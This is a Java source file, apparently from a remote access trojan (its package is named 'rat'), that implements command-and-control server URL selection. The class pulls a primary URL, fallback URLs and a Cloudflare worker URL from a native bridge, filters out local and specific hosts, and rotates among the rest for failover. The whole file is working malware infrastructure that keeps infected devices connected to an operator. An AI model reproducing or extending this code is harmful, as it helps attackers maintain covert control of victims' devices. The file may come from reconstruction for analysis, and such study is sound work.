package com.reconstruction.rat.network;

import com.reconstruction.rat.config.Config;
import com.reconstruction.rat.nativebridge.NativeBridge;
import com.reconstruction.rat.util.Logx;

import java.net.URI;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;

public final class UrlProvider {

    private static final String[] BLOCKED_HOSTS = {
            "localhost", "127.0.0.1", "0.0.0.0", "example.com", "64.188.62.110"
    };
    private static final String[] BLOCKED_MARKERS = {"workers.dev", "cf-worker", "cloudflare"};

    private int index;

    public List<String> candidates() {
        List<String> raw = new ArrayList<>();
        String primary = NativeBridge.getServerUrl();
        if (primary == null || primary.isEmpty()) {
            primary = "ws://" + Config.DEFAULT_HOST + ":" + Config.DEFAULT_PORT + Config.WS_PATH;
        }
        raw.add(primary);

        int fallbacks = NativeBridge.getFallbackUrlCount();
        for (int i = 0; i < fallbacks; i++) {
            String url = NativeBridge.getFallbackUrlAt(i);
            if (url != null && !url.isEmpty()) {
                raw.add(url);
            }
        }

        String worker = NativeBridge.getWorkerUrl();
        if (worker != null && !worker.isEmpty()) {
            raw.add(worker);
        }

        List<String> result = new ArrayList<>();
        for (String url : raw) {
            if (isUsable(url)) {
                result.add(url);
            }
        }
        return result;
    }

    public synchronized String next() {
        List<String> list = candidates();
        if (list.isEmpty()) {
            return null;
        }
        String url = list.get(Math.floorMod(index, list.size()));
        index++;
        return url;
    }

    public synchronized void reset() {
        index = 0;
    }

    private boolean isUsable(String url) {
        try {
            URI uri = new URI(url);
            String host = uri.getHost();
            if (host == null) {
                return false;
            }
            String lower = host.toLowerCase(Locale.ROOT);
            for (String blocked : BLOCKED_HOSTS) {
                if (lower.equals(blocked)) {
                    return false;
                }
            }
            for (String marker : BLOCKED_MARKERS) {
                if (url.contains(marker) && !url.contains("workers.dev/")) {

                    Logx.d("worker candidate: " + url);
                }
            }
            return true;
        } catch (Exception e) {
            return false;
        }
    }
}
